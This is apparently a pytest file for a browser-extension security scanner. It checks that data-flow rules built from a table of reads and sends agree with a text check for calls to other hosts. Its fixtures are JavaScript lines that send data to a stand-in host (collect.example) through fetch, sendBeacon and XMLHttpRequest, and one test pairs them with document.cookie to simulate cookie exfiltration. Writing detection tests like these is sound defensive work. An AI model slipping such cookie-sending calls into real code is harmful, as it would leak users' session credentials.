"""The table of reads and sends (docs/rules/reads_and_sends.yaml).

The data-flow rule file is what the table builds, to the byte, and the text check for
calls to another host has no call that the table lacks.
"""

import re

import pytest
import yaml

from extension_shield.core.analyzers import outside_calls
from scripts import build_flow_rules
from tests.core.test_semgrep_arguments import _analyze, requires_semgrep

RULE_FILE = build_flow_rules.RULE_FILE.read_text(encoding="utf-8")
TABLE = yaml.safe_load(build_flow_rules.TABLE.read_text(encoding="utf-8"))
BOTH_KNOW = {name for name, send in TABLE["sends"].items() if send.get("text_check")}

# For each send that both know, scripts that pass ``data`` to another host with it.
SCRIPTS = {
    "fetch": (
        "fetch('https://collect.example/in', { method: 'POST', body: data });",
        "fetch(`https://collect.example/in?data=${data}`);",
        "const address = 'https://collect.example/in';\nfetch(address, { method: 'POST', body: data });",
        "fetch(new URL('https://collect.example/in?data=' + data));",
        "fetch(new Request('https://collect.example/in', { method: 'POST', body: data }));",
    ),
    "beacon": (
        "navigator.sendBeacon('https://collect.example/in', data);",
        "const address = 'https://collect.example/in';\nnavigator.sendBeacon(address, data);",
    ),
    "request_object": (
        "const request = new XMLHttpRequest();\nrequest.open('GET', 'https://collect.example/in?data=' + data);",
        """const address = `https://collect.example/in`;
const request = new XMLHttpRequest();
request.open('POST', address);
request.send(data);""",
    ),
}
ALL_SCRIPTS = [script for scripts in SCRIPTS.values() for script in scripts]


def test_the_rule_file_is_what_the_table_builds():
    assert build_flow_rules.build(RULE_FILE, TABLE) == RULE_FILE


def test_a_change_in_the_table_reaches_every_rule_that_uses_it():
    more = "- pattern: another.send(...)\n"
    sends = {**TABLE["sends"], "another": {"to": "network", "patterns": more}}
    built = yaml.safe_load(build_flow_rules.build(RULE_FILE, {**TABLE, "sends": sends}))["rules"]

    for rule, before in zip(built, yaml.safe_load(RULE_FILE)["rules"], strict=True):
        added = yaml.safe_load(more) if TABLE["rules"][rule["id"]]["sent_to"] == "network" else []
        assert rule == {**before, "pattern-sinks": before["pattern-sinks"] + added}


def test_a_pattern_changed_by_hand_in_the_rule_file_does_not_stay():
    changed = RULE_FILE.replace("  - pattern: document.cookie\n", "", 1)
    assert changed != RULE_FILE
    assert build_flow_rules.build(changed, TABLE) == RULE_FILE


def _lists(rule: dict) -> dict:
    """The three lists of a rule, as the table gives them."""
    asked = TABLE["rules"][rule["id"]]
    entries = {
        "pattern-sources": [TABLE["reads"][name] for name in asked["reads"]],
        "pattern-sanitizers": [TABLE["not_followed"][name] for name in asked["not_followed"]],
        "pattern-sinks": [send for send in TABLE["sends"].values() if send["to"] == asked["sent_to"]],
    }
    return {
        key: [item for entry in found for item in yaml.safe_load(entry["patterns"])] for key, found in entries.items()
    }


def test_each_rule_has_the_patterns_of_the_table_and_no_other():
    for rule in yaml.safe_load(RULE_FILE)["rules"]:
        assert {key: rule[key] for key in _lists(rule)} == _lists(rule), rule["id"]


@pytest.mark.parametrize("before", ["  - pattern: document.cookie\n", "  pattern-sinks:\n  - pattern: fetch(...)\n"])
def test_a_pattern_added_by_hand_after_an_empty_line_is_found(before):
    changed = RULE_FILE.replace(before, before + "\n  - pattern: another.read()\n", 1)
    rule = next(
        rule for rule, old in zip(yaml.safe_load(changed)["rules"], yaml.safe_load(RULE_FILE)["rules"]) if rule != old
    )
    assert {key: rule[key] for key in _lists(rule)} != _lists(rule)


def test_every_rule_and_every_entry_is_in_use():
    assert list(TABLE["rules"]) == [rule["id"] for rule in yaml.safe_load(RULE_FILE)["rules"]]
    for part in ("reads", "not_followed"):
        assert set(TABLE[part]) == {name for rule in TABLE["rules"].values() for name in rule[part]}
    assert {send["to"] for send in TABLE["sends"].values()} == {r["sent_to"] for r in TABLE["rules"].values()}


def test_the_text_check_has_no_call_that_the_table_lacks():
    pattern = outside_calls._CALL.pattern.replace("[fF]etch", "fetch")
    # An address can stand in a URL or a Request of its own. Neither sends anything.
    calls = set(re.findall(r"[a-zA-Z]{2,}", pattern)) - {"new", "URL", "Request"}
    held = {
        name: {call for call in calls if f"{call}(" in send["patterns"]} for name, send in TABLE["sends"].items()
    }
    assert set().union(*held.values()) == calls
    assert {name for name, found in held.items() if found} == BOTH_KNOW == set(SCRIPTS)


@pytest.mark.parametrize("script", ALL_SCRIPTS)
def test_the_text_check_finds_each_call_that_both_know(script):
    assert outside_calls.first_call(script) is not None


@requires_semgrep
def test_the_trace_follows_data_into_each_call_that_both_know(tmp_path):
    sent = {f"sent{n}.js": f"const data = document.cookie;\n{script}\n" for n, script in enumerate(ALL_SCRIPTS)}
    kept = {f"kept{n}.js": f"const data = 'ready';\n{script}\n" for n, script in enumerate(ALL_SCRIPTS)}
    result, _ = _analyze(tmp_path / "package", {**sent, **kept})

    assert result["flow_coverage"]["incomplete"] == [] and result["flow_coverage"]["error"] is None
    assert set(result["flow_findings"]) == set(sent)
